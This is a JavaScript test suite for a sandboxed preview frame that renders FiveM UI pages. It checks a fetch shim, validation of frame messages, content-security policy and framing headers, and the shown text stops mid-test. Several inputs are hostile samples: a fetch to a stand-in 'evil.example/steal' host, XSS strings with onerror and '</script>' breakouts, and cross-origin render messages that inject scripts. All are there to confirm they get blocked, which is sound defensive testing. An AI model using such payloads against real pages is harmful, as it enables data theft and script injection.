import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';
import {
  answerFor, assemblePreview, callbackAnswers, elementLabel, eventLabel, hasOwnPreview, hasUi, localPath, pageName,
  previewRuntime, readPreviewMessage, staticSignatures, uiPageOf,
} from '../src/lib/nuiPreview.ts';
import { editLabel } from '../src/lib/designMode.ts';
import { buildCsp } from '../csp.ts';

// The UI Preview, the browser half (src/lib/nuiPreview.ts): the page
// assembled from a generation's files, the FiveM stand-in that runs in the
// sandboxed frame before the page's own scripts, and what the parent accepts
// from the frame. The backend reads the same files (backend/nui_preview.py).

const read = (path) => readFileSync(new URL(`../../backend/tests/fixtures/ui/corner-shop/${path}`, import.meta.url), 'utf8');
const SHOP = ['fxmanifest.lua', 'config.lua', 'client.lua', 'html/index.html', 'html/style.css', 'html/script.js']
  .map((name) => ({ name, content: read(name) }));

// ─── a window for the runtime ────────────────────────────────────────────────

class FakeMessageEvent extends Event {
  constructor(type, init = {}) {
    super(type);
    this.data = init.data;
    this.source = init.source ?? null;
  }
}

function fakeWindow() {
  const win = new EventTarget();
  const parent = { sent: [], postMessage(msg) { this.sent.push(structuredClone(msg)); } };
  const realFetches = [];
  Object.assign(win, {
    parent,
    document: {
      documentElement: { style: {} },
      body: null,
      createElement: () => ({ style: {}, setAttribute() {}, isConnected: true }),
      querySelector: () => null,
      querySelectorAll: () => [],
    },
    URL, Response, Event, MessageEvent: FakeMessageEvent, setTimeout, structuredClone,
    setInterval: () => 1, clearInterval() {},
    fetch: (...args) => { realFetches.push(args); return Promise.reject(new Error('the real network')); },
  });
  return { win, parent, realFetches };
}

/** A message the parent (or anyone) posts into the frame. */
function deliver(win, data, source) {
  win.dispatchEvent(new FakeMessageEvent('message', { data: structuredClone(data), source }));
}

const CONFIG = { resource: 'corner-shop', page: 'html/index.html', statics: [] };

test('a line that only picks the resource name is no browser preview', () => {
  // What generated pages really write (esx_coffeeshop, qb-fishingjob…): they need the
  // Lua's open event like any other, and had got an empty shell.
  for (const line of [
    "var RES = typeof GetParentResourceName === 'function' ? GetParentResourceName() : 'esx_coffeeshop';",
    "var RES = (typeof GetParentResourceName === 'function') ? GetParentResourceName() : 'qb-shop';",
    "const r = typeof window.GetParentResourceName === \"function\" ? window.GetParentResourceName() : 'x';",
    "return typeof GetParentResourceName !== 'undefined' ? GetParentResourceName() : 'x';",
    "const r = typeof GetParentResourceName === 'undefined' ? 'x' : GetParentResourceName();",
    "const r = typeof GetParentResourceName !== 'function' ? 'x' : GetParentResourceName();",
  ]) assert.ok(!hasOwnPreview(line), line);
  const files = SHOP.map((f) => (f.name === 'html/script.js'
    ? { ...f, content: `var RES = typeof GetParentResourceName === 'function' ? GetParentResourceName() : 'x';\n${f.content}` } : f));
  assert.equal(assemblePreview(files, 'corner-shop').ownPreview, false);
});

test('a page that branches on the game still has its own preview, beside a name line too', () => {
  assert.ok(hasOwnPreview("if (typeof GetParentResourceName === 'undefined') { showSample(); }"));
  assert.ok(hasOwnPreview("const inGame = typeof GetParentResourceName === 'function';"));
  assert.ok(hasOwnPreview([
    "var RES = typeof GetParentResourceName === 'function' ? GetParentResourceName() : 'x';",
    "if (typeof GetParentResourceName !== 'function') showSample();",
  ].join('\n')));
});

test('storage and cookies work for the page, which the sandbox refuses it', () => {
  // A sandboxed document's localStorage, sessionStorage and document.cookie
  // throw SecurityError: a converted page that reads its settings at the top
  // of its script died before it registered its message listener.
  const { win } = fakeWindow();
  const refused = { get() { throw new Error('SecurityError'); }, set() { throw new Error('SecurityError'); }, configurable: true };
  Object.defineProperty(win, 'localStorage', refused);
  Object.defineProperty(win, 'sessionStorage', refused);
  Object.defineProperty(win.document, 'cookie', refused);
  previewRuntime(win, CONFIG);
  assert.equal(win.localStorage.getItem('hud'), null);
  win.localStorage.setItem('hud', 1);
  assert.equal(win.localStorage.getItem('hud'), '1');
  assert.equal(win.localStorage.length, 1);
  assert.equal(win.localStorage.key(0), 'hud');
  assert.equal(win.sessionStorage.getItem('hud'), null);
  win.localStorage.removeItem('hud');
  assert.equal(win.localStorage.length, 0);
  win.sessionStorage.setItem('a', 'b');
  win.sessionStorage.clear();
  assert.equal(win.sessionStorage.getItem('a'), null);
  assert.equal(win.document.cookie, '');
  win.document.cookie = 'a=1';
  assert.equal(win.document.cookie, '');
});

test('the shim: GetParentResourceName returns the resource', () => {
  const { win } = fakeWindow();
  previewRuntime(win, CONFIG);
  assert.equal(win.GetParentResourceName(), 'corner-shop');
});

test('a page with its own browser preview runs it: the shim leaves GetParentResourceName undefined', () => {
  // What ai/prompts/nui_design.md asks every build for, as a generated phone wrote it.
  const own = "var IS_GAME = typeof window.GetParentResourceName === 'function';\nif (!IS_GAME) { showSamples(); }";
  assert.ok(hasOwnPreview(own));
  assert.ok(hasOwnPreview("if (typeof GetParentResourceName !== 'undefined') { post('ready'); }"));
  assert.ok(hasOwnPreview("const inGame = 'GetParentResourceName' in window;"));
  assert.ok(!hasOwnPreview("fetch(`https://${GetParentResourceName()}/buy`)"));
  const files = [
    { name: 'fxmanifest.lua', content: "ui_page 'html/index.html'" },
    { name: 'html/index.html', content: '<html><head><script src="app.js"></script></head><body></body></html>' },
    { name: 'html/app.js', content: own },
  ];
  assert.equal(assemblePreview(files, 'rpf-phone').ownPreview, true);
  assert.equal(assemblePreview(SHOP, 'corner-shop').ownPreview, false);     // the shop needs the Lua's events
  const { win } = fakeWindow();
  previewRuntime(win, { ...CONFIG, ownPreview: true });
  assert.equal(typeof win.GetParentResourceName, 'undefined');
});

test('the shim: a fetch to the resource is a logged NUI callback answered {"ok":true}, never the network', async () => {
  const { win, parent, realFetches } = fakeWindow();
  previewRuntime(win, CONFIG);
  const res = await win.fetch(`https://${win.GetParentResourceName()}/buy`, { method: 'POST', body: '{"item":"water"}' });
  assert.deepEqual(await res.json(), { ok: true });
  await win.fetch('https://cfx-nui-corner-shop/close', { method: 'post', body: '{}' });
  assert.deepEqual(parent.sent, [
    { rpforge: 'callback', name: 'buy', method: 'POST', body: '{"item":"water"}' },
    { rpforge: 'callback', name: 'close', method: 'POST', body: '{}' },
  ]);
  assert.equal(realFetches.length, 0);
});

test('the shim: a callback the Lua answers gets that answer, any other {"ok":true} (2026-11-23)', async () => {
  // An MDT search: the server's rows, read from its SELECT (backend nui_lua).
  const rows = [{ citizenid: 'ABC12345', firstname: 'John' }, { citizenid: 'QWE67890', firstname: 'Maria' }];
  const callbacks = callbackAnswers([{ name: 'searchCitizens', response: rows }, { name: 'close', response: 'ok' },
    { name: 'searchCitizens', response: [] }, { name: '', response: 1 }, { name: 'x' }]);
  assert.deepEqual(Object.keys(callbacks), ['searchCitizens', 'close']);       // the first answer per name
  const { win, parent } = fakeWindow();
  previewRuntime(win, { ...CONFIG, callbacks });
  const res = await win.fetch('https://corner-shop/searchCitizens', { method: 'POST', body: '{"query":"jo"}' });
  assert.deepEqual(await res.json(), rows);
  assert.equal(await (await win.fetch('https://corner-shop/close', { method: 'POST' })).json(), 'ok');
  assert.deepEqual(await (await win.fetch('https://corner-shop/buy', { method: 'POST' })).json(), { ok: true });
  // Names from Object.prototype are no answers.
  assert.deepEqual(await (await win.fetch('https://corner-shop/toString', { method: 'POST' })).json(), { ok: true });
  assert.deepEqual(parent.sent.map((m) => m.name), ['searchCitizens', 'close', 'buy', 'toString']);
  // What the developer log shows the page got.
  assert.equal(answerFor('searchCitizens', callbacks), JSON.stringify(rows));
  assert.equal(answerFor('buy', callbacks), '{"ok":true}');
});

test('the shim: XMLHttpRequest gets the same answers', async () => {
  const { win } = fakeWindow();
  class XHR extends EventTarget { open() {} send() {} }
  win.XMLHttpRequest = XHR;
  previewRuntime(win, { ...CONFIG, callbacks: callbackAnswers([{ name: 'balance', response: { balance: 1000 } }]) });
  const xhr = new win.XMLHttpRequest();
  xhr.responseType = 'json';
  const loaded = new Promise((resolve) => xhr.addEventListener('load', resolve));
  xhr.open('POST', 'https://corner-shop/balance');
  xhr.send('{}');
  await loaded;
  assert.deepEqual(xhr.response, { balance: 1000 });
  assert.equal(xhr.responseText, '{"balance":1000}');
});

test('assemblePreview carries the answers and the way the page runs', () => {
  const out = assemblePreview(SHOP, 'corner-shop', { callbacks: [{ name: 'buy', response: { ok: true, left: 4 } }] });
  assert.equal(out.mode, 'game');
  assert.ok(out.html.includes('"callbacks":{"buy":"{\\"ok\\":true,\\"left\\":4}"}'));
  // A page with its own preview runs it by default, and as in the game when asked.
  const files = [
    { name: 'fxmanifest.lua', content: "ui_page 'html/index.html'" },
    { name: 'html/index.html', content: '<html><head><script src="app.js"></script></head><body></body></html>' },
    { name: 'html/app.js', content: "if (typeof GetParentResourceName !== 'function') { showSamples(); }" },
  ];
  const own = assemblePreview(files, 'phone');
  assert.deepEqual([own.ownPreview, own.mode], [true, 'own']);
  assert.ok(own.html.includes('"ownPreview":true'));
  const game = assemblePreview(files, 'phone', { mode: 'game' });
  assert.deepEqual([game.ownPreview, game.mode], [true, 'game']);
  assert.ok(game.html.includes('"ownPreview":false'));
  // An answer can't end the runtime's script element.
  const evil = assemblePreview(SHOP, 'corner-shop', { callbacks: [{ name: 'x', response: '</script><img src=x>' }] });
  assert.equal((evil.html.match(/<\/script>/g) || []).length, (assemblePreview(SHOP, 'corner-shop').html.match(/<\/script>/g) || []).length);
});

test('the shim: anything else is refused, and the parent is told', async () => {
  const { win, parent, realFetches } = fakeWindow();
  previewRuntime(win, CONFIG);
  await assert.rejects(win.fetch('https://evil.example/steal?t=1'), /no network access/);
  await assert.rejects(win.fetch('https://other-resource/buy'), /no network access/);
  assert.deepEqual(parent.sent.map((m) => m.rpforge), ['blocked', 'blocked']);
  assert.equal(parent.sent[0].url, 'https://evil.example/steal?t=1');
  assert.equal(realFetches.length, 0);
});

test('the shim: a long body is cut, a non-text body named', async () => {
  const { win, parent } = fakeWindow();
  previewRuntime(win, CONFIG);
  await win.fetch('https://corner-shop/big', { method: 'POST', body: 'x'.repeat(5000) });
  await win.fetch('https://corner-shop/blob', { method: 'POST', body: new Uint8Array(3) });
  assert.equal(parent.sent[0].body.length, 2000);
  assert.equal(parent.sent[1].body, '[Uint8Array]');
});

test('the shim: XMLHttpRequest ($.post) to the resource is answered without the network', async () => {
  const { win, parent } = fakeWindow();
  const sends = [];
  class XHR extends EventTarget {
    open(method, url) { this.opened = [method, url]; }
    send(body) { sends.push(body); }
  }
  win.XMLHttpRequest = XHR;
  previewRuntime(win, CONFIG);
  const xhr = new win.XMLHttpRequest();
  const loaded = new Promise((resolve) => xhr.addEventListener('load', resolve));
  xhr.open('POST', 'https://corner-shop/buy');
  xhr.send('{"item":"bread"}');
  await loaded;
  assert.equal(xhr.status, 200);
  assert.equal(xhr.responseText, '{"ok":true}');
  assert.equal(sends.length, 0);
  assert.deepEqual(parent.sent, [{ rpforge: 'callback', name: 'buy', method: 'POST', body: '{"item":"bread"}' }]);
  const other = new win.XMLHttpRequest();
  other.open('GET', 'https://cdn.example/lib.js');
  other.send();
  assert.equal(sends.length, 1);                       // left to the browser, whose policy refuses it
  assert.equal(parent.sent[1].rpforge, 'blocked');
});

test('the shim: an event from the parent reaches the page as SendNUIMessage would, and nothing else of ours does', () => {
  const { win, parent } = fakeWindow();
  previewRuntime(win, CONFIG);
  const seen = [];
  win.addEventListener('message', (e) => seen.push(e.data));      // the page's own listener, after the shim
  deliver(win, { rpforge: 'event', payload: { action: 'open', items: [{ name: 'water' }] } }, parent);
  deliver(win, { rpforge: 'picker', on: true }, parent);
  assert.deepEqual(seen, [{ action: 'open', items: [{ name: 'water' }] }]);
});

test('the shim: messages from anyone but the parent pass untouched', () => {
  const { win } = fakeWindow();
  previewRuntime(win, CONFIG);
  const seen = [];
  win.addEventListener('message', (e) => seen.push(e.data));
  // The page's own postMessage, or another frame pretending to be the parent.
  deliver(win, { rpforge: 'event', payload: { action: 'x' } }, win);
  deliver(win, { rpforge: 'picker', on: true }, { postMessage() {} });
  assert.deepEqual(seen.map((d) => d.rpforge), ['event', 'picker']);
});

// ─── the picker, tracking and visibility (Design mode) ──────────────────────

/** A DOM element as far as the runtime reads one. */
function el(tag, { id = '', classes = [], rect = [0, 0, 0, 0], style = {}, text = '', children = [] } = {}) {
  const [left, top, width, height] = rect;
  const node = {
    nodeType: 1, tagName: tag.toUpperCase(), id, classList: classes, isConnected: true, attrs: {},
    style: { ...style },
    hasAttribute(n) { return n in this.attrs; },
    removeAttribute(n) { delete this.attrs[n]; },
    // As a browser lays it out: no box inside a display:none ancestor.
    getBoundingClientRect: () => {
      for (let n = node; n; n = n.parentElement) {
        if (n.style.display === 'none') return { left: 0, top: 0, width: 0, height: 0, right: 0, bottom: 0 };
      }
      return { left, top, width, height, right: left + width, bottom: top + height };
    },
    children, childNodes: text ? [{ nodeType: 3, nodeValue: text }] : [], parentElement: null,
    innerText: text, outerHTML: `<${tag}>${text}</${tag}>`,
    querySelectorAll: () => children.flatMap((c) => [c, ...c.querySelectorAll()]),
  };
  node.style.setProperty = (k, v) => { node.style[k] = v; };
  children.forEach((c) => { c.parentElement = node; });
  return node;
}

/** The corner shop's page, hidden until the Lua opens it. */
function shopPage() {
  const button = el('button', { classes: ['btn', 'close-btn'], rect: [1500, 600, 120, 40], text: 'Close' });
  const app = el('div', { id: 'app', classes: ['shop', 'hidden'], rect: [1400, 200, 460, 500], style: { display: 'none' },
    children: [button] });
  const script = el('script');
  const body = el('body', { children: [app, script] });
  const { win, parent } = fakeWindow();
  Object.assign(win.document, {
    body,
    querySelector: (s) => ({ '#app': app, '#app > button.btn.close-btn': button }[s] ?? null),
    querySelectorAll: (s) => (s === '#app' ? [app] : []),
  });
  previewRuntime(win, { ...CONFIG, statics: ['button.close-btn', 'div#app'] });
  return { win, parent, app, button };
}

class TargetEvent extends Event {
  constructor(type, target, init = {}) {
    super(type);
    this.realTarget = target;
    Object.assign(this, { ctrlKey: false, metaKey: false, altKey: false, ...init });
  }
  get target() { return this.realTarget; }
}

test('the picker posts what is under the pointer and what was clicked, with where it is', () => {
  const { win, parent, app, button } = shopPage();
  app.style.display = 'block';                                    // the Lua has opened it
  win.dispatchEvent(new TargetEvent('mouseover', button));
  assert.equal(parent.sent.length, 0);                            // not picking: nothing
  deliver(win, { rpforge: 'picker', on: true }, parent);
  win.dispatchEvent(new TargetEvent('mouseover', button));
  assert.deepEqual(parent.sent.at(-1), { rpforge: 'hover', rect: { x: 1500, y: 600, w: 120, h: 40 }, tag: 'button' });
  let pageSaw = false;
  win.addEventListener('click', () => { pageSaw = true; });
  win.dispatchEvent(new TargetEvent('click', button));
  assert.equal(pageSaw, false);                                   // the page's own handler never runs
  const picked = parent.sent.at(-1);
  assert.equal(picked.rpforge, 'picked');
  assert.deepEqual(picked.rect, { x: 1500, y: 600, w: 120, h: 40 });
  assert.equal(picked.element.selector, '#app > button.btn.close-btn');
  assert.equal(picked.element.file, 'html/index.html');
  deliver(win, { rpforge: 'picker', on: false }, parent);
  assert.deepEqual(parent.sent.at(-1), { rpforge: 'hover', rect: null, tag: '' });
});

test('tracked elements: their rects are posted, a missing one as null', () => {
  const { win, parent, app } = shopPage();
  app.style.display = 'block';
  deliver(win, { rpforge: 'track', items: [{ id: 'pin-1', selector: '#app > button.btn.close-btn' },
    { id: 'pin-2', selector: '.gone' }, { id: 7, selector: '#app' }] }, parent);
  assert.deepEqual(parent.sent.at(-1), { rpforge: 'rects', rects: [
    { id: 'pin-1', rect: { x: 1500, y: 600, w: 120, h: 40 } }, { id: 'pin-2', rect: null }] });
});

test('never an empty screen: check says nothing shows, reveal shows the page\'s hidden containers', () => {
  const { win, parent, app } = shopPage();
  deliver(win, { rpforge: 'check' }, parent);
  assert.deepEqual(parent.sent.at(-1), { rpforge: 'visibility', visible: false });
  deliver(win, { rpforge: 'reveal' }, parent);
  assert.deepEqual(parent.sent.at(-1), { rpforge: 'revealed', count: 1 });   // #app, not the <script>
  assert.equal(app.style.display, 'block');
  deliver(win, { rpforge: 'check' }, parent);
  assert.deepEqual(parent.sent.at(-1), { rpforge: 'visibility', visible: true });
});

test('S and Esc over the page reach the parent, unless the page\'s own input has the keyboard', () => {
  const { win, parent, app } = shopPage();
  win.dispatchEvent(Object.assign(new TargetEvent('keydown', app, { key: 's' })));
  win.dispatchEvent(new TargetEvent('keydown', app, { key: 'Escape' }));
  win.dispatchEvent(new TargetEvent('keydown', el('input'), { key: 's' }));
  win.dispatchEvent(new TargetEvent('keydown', app, { key: 's', metaKey: true }));
  win.dispatchEvent(new TargetEvent('keydown', app, { key: 'x' }));
  assert.deepEqual(parent.sent, [{ rpforge: 'key', key: 's' }, { rpforge: 'key', key: 'Escape' }]);
});

test('the shim is self-contained: its source text runs on its own', () => {
  const { win, parent } = fakeWindow();
  vm.runInNewContext(`(${previewRuntime.toString()})(win, cfg)`, { win, cfg: CONFIG });
  assert.equal(win.GetParentResourceName(), 'corner-shop');
  return win.fetch('https://corner-shop/close').then(() => assert.equal(parent.sent[0].name, 'close'));
});

// ─── what the parent accepts ─────────────────────────────────────────────────

const ELEMENT = { selector: '#app > button.btn.close-btn', tag: 'button', id: null, classes: ['btn', 'close-btn'],
  text: 'Close', html: '<button class="btn close-btn">Close</button>', file: 'html/index.html' };

test('the parent ignores messages that are not from the preview frame', () => {
  const frame = { name: 'the frame' };
  const picked = { rpforge: 'picked', element: ELEMENT };
  assert.equal(readPreviewMessage({ source: { name: 'another window' }, data: picked }, frame), null);
  assert.equal(readPreviewMessage({ source: null, data: picked }, frame), null);
  assert.equal(readPreviewMessage({ source: frame, data: picked }, null), null);       // no frame yet
  assert.deepEqual(readPreviewMessage({ source: frame, data: picked }, frame), { type: 'picked', element: ELEMENT, rect: null });
});

test('the parent checks every field of what the frame sends', () => {
  const frame = {};
  const read = (data) => readPreviewMessage({ source: frame, data }, frame);
  assert.equal(read({ rpforge: 'picked', element: { ...ELEMENT, tag: '<img src=x onerror=alert(1)>' } }), null);
  assert.equal(read({ rpforge: 'picked', element: { ...ELEMENT, html: 'x'.repeat(3000) } }), null);
  assert.equal(read({ rpforge: 'picked', element: { ...ELEMENT, classes: ['ok', 'not ok'] } }), null);
  assert.equal(read({ rpforge: 'picked', element: { ...ELEMENT, id: '"><script>' } }), null);
  assert.equal(read({ rpforge: 'picked', element: { ...ELEMENT, selector: 'x'.repeat(501) } }), null);
  assert.equal(read({ rpforge: 'callback', name: 'buy', method: 'POST', body: 7 }), null);
  assert.equal(read({ rpforge: 'render', html: '<p>' }), null);                         // never from the frame
  assert.equal(read('a string'), null);
  assert.equal(read([1, 2]), null);
  assert.deepEqual(read({ rpforge: 'callback', name: 'buy\u0007', method: 'POST', body: '{}' }),
    { type: 'callback', name: 'buy', method: 'POST', body: '{}' });
  assert.deepEqual(read({ rpforge: 'error', message: 'x is not defined', line: 3 }), { type: 'error', message: 'x is not defined', line: 3 });
});

test('the parent checks Design mode\'s messages too: rects, hover, keys', () => {
  const frame = {};
  const read = (data) => readPreviewMessage({ source: frame, data }, frame);
  const rect = { x: 10, y: -5, w: 100, h: 20 };
  assert.deepEqual(read({ rpforge: 'picked', element: ELEMENT, rect }), { type: 'picked', element: ELEMENT, rect });
  assert.deepEqual(read({ rpforge: 'picked', element: ELEMENT }), { type: 'picked', element: ELEMENT, rect: null });
  assert.equal(read({ rpforge: 'picked', element: ELEMENT, rect: { ...rect, w: -1 } }), null);
  assert.equal(read({ rpforge: 'picked', element: ELEMENT, rect: { ...rect, x: Infinity } }), null);
  assert.equal(read({ rpforge: 'picked', element: ELEMENT, rect: { ...rect, y: '5' } }), null);
  assert.deepEqual(read({ rpforge: 'hover', rect, tag: 'button' }), { type: 'hover', rect, tag: 'button' });
  assert.deepEqual(read({ rpforge: 'hover', rect: null }), { type: 'hover', rect: null, tag: '' });
  assert.equal(read({ rpforge: 'hover', rect, tag: '<img onerror=x>' }), null);
  assert.deepEqual(read({ rpforge: 'rects', rects: [{ id: 'pin-1', rect }, { id: 'pin-2', rect: null }] }),
    { type: 'rects', rects: { 'pin-1': rect, 'pin-2': null } });
  assert.equal(read({ rpforge: 'rects', rects: [{ id: 'pin-1', rect: 'x' }] }), null);
  assert.equal(read({ rpforge: 'rects', rects: Array.from({ length: 21 }, (_, i) => ({ id: `p${i}`, rect: null })) }), null);
  assert.deepEqual(read({ rpforge: 'visibility', visible: false }), { type: 'visibility', visible: false });
  assert.equal(read({ rpforge: 'visibility', visible: 'no' }), null);
  assert.deepEqual(read({ rpforge: 'key', key: 's' }), { type: 'key', key: 's' });
  assert.equal(read({ rpforge: 'key', key: 'Enter' }), null);
  // Still only from the frame itself.
  assert.equal(readPreviewMessage({ source: {}, data: { rpforge: 'key', key: 'Escape' } }, frame), null);
});

// ─── the page ────────────────────────────────────────────────────────────────

test('the page is fxmanifest\'s ui_page, else the index', () => {
  assert.equal(pageName(SHOP), 'html/index.html');
  assert.equal(uiPageOf("ui_page('ui/app.html')"), 'ui/app.html');
  assert.equal(uiPageOf("-- ui_page 'old.html'\n"), null);
  const noManifest = [{ name: 'web/a.html', content: '' }, { name: 'web/index.html', content: '' }];
  assert.equal(pageName(noManifest), 'web/index.html');
  assert.ok(hasUi(SHOP));
  assert.ok(!hasUi(SHOP.filter((f) => !f.name.endsWith('.html'))));
});

test('page references resolve like the backend\'s', () => {
  assert.equal(localPath('style.css', 'html'), 'html/style.css');
  assert.equal(localPath('./js/app.js?v=2', 'html'), 'html/js/app.js');
  assert.equal(localPath('nui://corner-shop/html/a.js', 'html/x'), 'html/a.js');
  assert.equal(localPath('https://cfx-nui-corner-shop/html/a.css', ''), 'html/a.css');
  assert.equal(localPath('/html/a.css', 'html'), 'html/a.css');
  assert.equal(localPath('https://code.jquery.com/jquery.min.js', 'html'), null);
  assert.equal(localPath('//fonts.googleapis.com/css', 'html'), null);
  assert.equal(localPath('../../secret.lua', 'html'), null);
  assert.equal(localPath('data:text/css,a', 'html'), null);
});

test('assemblePreview: local files written in, the runtime first, nothing from the network', () => {
  const files = SHOP.map((f) => (f.name === 'html/index.html' ? { ...f, content: f.content.replace('</head>',
    '    <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Rajdhani">\n'
    + '    <script src="https://code.jquery.com/jquery-3.7.1.min.js"></script>\n'
    + '    <script src="missing.js"></script>\n</head>') } : f));
  const out = assemblePreview(files, 'corner-shop');
  assert.equal(out.page, 'html/index.html');
  assert.deepEqual(out.blocked, ['https://fonts.googleapis.com/css2?family=Rajdhani', 'https://code.jquery.com/jquery-3.7.1.min.js']);
  assert.deepEqual(out.missing, ['html/missing.js']);
  assert.ok(!out.html.includes('googleapis'));
  assert.ok(!out.html.includes('src="script.js"'));
  assert.ok(out.html.includes('.close-btn { background: #000; color: #fff; }'));             // style.css, inline
  assert.ok(out.html.includes("window.addEventListener('message'"));                         // script.js, inline
  const runtime = out.html.indexOf('data-rpforge-runtime');
  assert.ok(runtime > out.html.indexOf('<head>') && runtime < out.html.indexOf('<style'));
  assert.ok(out.html.includes('"resource":"corner-shop"'));
  assert.ok(out.html.startsWith('<!DOCTYPE html>'));
});

test('assemblePreview: a script can\'t end its own element, and deferred ones run after the page', () => {
  const files = [
    { name: 'fxmanifest.lua', content: "ui_page 'index.html'" },
    { name: 'index.html', content: '<html><head><script defer src="late.js"></script><script src="now.js"></script></head><body><p>x</p></body></html>' },
    { name: 'late.js', content: 'console.log("late")' },
    { name: 'now.js', content: 'const s = "</script><img src=x onerror=alert(1)>";' },
  ];
  const { html } = assemblePreview(files, 'r</script>');
  assert.ok(html.includes('"</script\\>') || html.includes('<\\/script><img'));
  assert.equal((html.match(/<\/script>/g) || []).length, 3);                   // runtime, now.js, late.js
  assert.ok(html.indexOf('console.log("late")') > html.indexOf('<p>x</p>'));
  assert.ok(!html.includes('"resource":"r</script>"'));                         // the config can't close it either
});

test('staticSignatures: what the HTML holds, not what a script builds', () => {
  const sigs = staticSignatures(read('html/index.html'));
  assert.ok(sigs.includes('button.close-btn'));
  assert.ok(sigs.includes('div#app'));
  assert.ok(!sigs.includes('div.item'));                                         // renderItems builds those
});

test('labels', () => {
  assert.equal(elementLabel(ELEMENT), "button.btn.close-btn – 'Close'");
  assert.equal(elementLabel({ tag: 'div', id: 'app', classes: ['shop'], text: '' }), 'div#app');
  assert.equal(editLabel(0, 2), 'Edit element · Free (2 left)');
  assert.equal(editLabel(1, 0), 'Edit element · 1 credit');
  assert.equal(eventLabel({ key: 'action', value: 'open', payload: {} }), 'action: open');
  assert.equal(eventLabel({ key: null, value: null, payload: { a: 1, b: 2 } }), '{ a, b }');
});

// ─── the frame's isolation ───────────────────────────────────────────────────

const directives = (csp) => Object.fromEntries(csp.split(';').map((d) => {
  const [name, ...values] = d.trim().split(/\s+/);
  return [name, values];
}));
const shell = readFileSync(new URL('../public/nui-preview.html', import.meta.url), 'utf8');
const shellCsp = /http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(shell)[1];

test('the frame has its own strict policy: inline code only, no network', () => {
  const d = directives(shellCsp);
  assert.deepEqual(d['default-src'], ["'none'"]);
  assert.deepEqual(d['connect-src'], ["'none'"]);
  assert.deepEqual(d['script-src'], ["'unsafe-inline'"]);
  assert.deepEqual(d['img-src'], ['data:', 'blob:']);
  assert.deepEqual(d['form-action'], ["'none'"]);
  assert.ok(!shellCsp.includes("'self'"));
  assert.ok(!shellCsp.includes('http'));
});

const vercel = JSON.parse(readFileSync(new URL('../vercel.json', import.meta.url), 'utf8'));
/** The rule that sends the site-wide headers (X-Frame-Options: DENY), as a pattern over a whole path. */
const siteHeaders = vercel.headers.find((h) => h.headers.some((x) => x.key === 'X-Frame-Options' && x.value === 'DENY'));
const sitePattern = new RegExp(`^${siteHeaders.source}$`);

test('vercel.json sends the frame the same policy, framed by the site only and sandboxed', () => {
  const own = vercel.headers.find((h) => h.source === '/nui-preview.html');
  const header = Object.fromEntries(own.headers.map((h) => [h.key, h.value]));
  // The two directives a <meta> cannot carry. `sandbox` keeps the document's
  // origin opaque however it is opened, also without the frame's attribute.
  assert.equal(header['Content-Security-Policy'], `${shellCsp}; frame-ancestors 'self'; sandbox allow-scripts`);
  assert.equal(header['X-Frame-Options'], 'SAMEORIGIN');
  // The site-wide DENY never reaches it (both would be sent otherwise).
  assert.ok(!sitePattern.test('/nui-preview.html'));
  assert.ok(sitePattern.test('/scriptforge'));
});

test('only the exact preview path is spared the site-wide headers', () => {
  // The exclusion had no end anchor: /nui-preview.html/ (served as the shell,
  // with a 200) and the 404s beside it matched neither rule and went out with
  // no headers at all — any site could frame the shell without a sandbox.
  for (const path of ['/nui-preview.html/', '/nui-preview.htmlx', '/nui-preview.html/x', '/nui-preview.html.map']) {
    assert.ok(sitePattern.test(path), path);
  }
  assert.ok(!sitePattern.test('/nui-preview.html'));
  // Exactly one rule for every path: never both, never neither.
  const own = new RegExp(`^${vercel.headers.find((h) => h.source === '/nui-preview.html').source.replace('.', '\\.')}$`);
  for (const path of ['/', '/scriptforge', '/nui-preview.html', '/nui-preview.html/', '/nui-preview.htmlx', '/x/nui-preview.html']) {
    assert.equal(Number(sitePattern.test(path)) + Number(own.test(path)), 1, path);
  }
  assert.equal(vercel.trailingSlash, undefined);
});

// ─── the shell's own script ──────────────────────────────────────────────────

const shellScript = /<script>([\s\S]*?)<\/script>/.exec(shell)[1];

/** The shell's script run in a frame served from `site`: what it wrote into
 *  its document, what it told its parent, and a way to post a message to it. */
function runShell(site, { framed = true } = {}) {
  const parent = { sent: [], postMessage(msg) { this.sent.push(structuredClone(msg)); } };
  const written = [];
  const win = new EventTarget();
  win.parent = framed ? parent : win;
  win.location = { origin: site };
  const document = { open() {}, write(html) { written.push(html); }, close() {} };
  vm.runInNewContext(shellScript, { window: win, document, location: win.location });
  const post = (data, origin, source = parent) => {
    const event = new Event('message');
    Object.assign(event, { data, origin, source });
    win.dispatchEvent(event);
  };
  return { parent, written, post };
}

test('the shell renders only what its own site posts', () => {
  const site = 'https://www.rpforge.co';
  const { parent, written, post } = runShell(site);
  assert.deepEqual(parent.sent, [{ rpforge: 'ready' }]);
  // A page on another site that frames the shell is its parent too, so the
  // source check alone let it write a page of its own into the site's origin.
  post({ rpforge: 'render', html: '<script>stolen()</script>' }, 'https://evil.example');
  post({ rpforge: 'render', html: '<script>stolen()</script>' }, 'https://www.rpforge.co.evil.example');
  post({ rpforge: 'render', html: '<script>stolen()</script>' }, 'null');   // a sandboxed or data: parent
  assert.deepEqual(written, []);
  // The site's own page (Design mode) is accepted: in the sandboxed frame
  // location.origin is still the site's, and event.origin the parent's.
  post({ rpforge: 'render', html: '<p>shop</p>' }, site);
  assert.deepEqual(written, ['<p>shop</p>']);
});

test('the shell still takes a render from its parent only, and nothing else', () => {
  const site = 'https://www.rpforge.co';
  const { written, post } = runShell(site);
  post({ rpforge: 'render', html: '<p>x</p>' }, site, { postMessage() {} });   // a sibling frame of the site
  post({ rpforge: 'event', html: '<p>x</p>' }, site);
  post({ rpforge: 'render', html: 7 }, site);
  post(null, site);
  assert.deepEqual(written, []);
  // Opened as a page of its own it listens to no one.
  const top = runShell(site, { framed: false });
  top.post({ rpforge: 'render', html: '<p>x</p>' }, site, top.parent);
  assert.deepEqual(top.written, []);
});

test('the site may frame its own preview, and still runs no inline script', () => {
  const d = directives(buildCsp({ apiOrigin: 'https://api.example.com', inlineScripts: [] }));
  assert.ok(d['frame-src'].includes("'self'"));
  assert.ok(!d['script-src'].includes("'unsafe-inline'"));
});

test('the preview frame is sandboxed to scripts only — never allow-same-origin', () => {
  const component = readFileSync(new URL('../src/components/chat/DesignMode.tsx', import.meta.url), 'utf8');
  assert.ok(component.includes('sandbox="allow-scripts"'));
  assert.ok(!component.includes('allow-same-origin'));
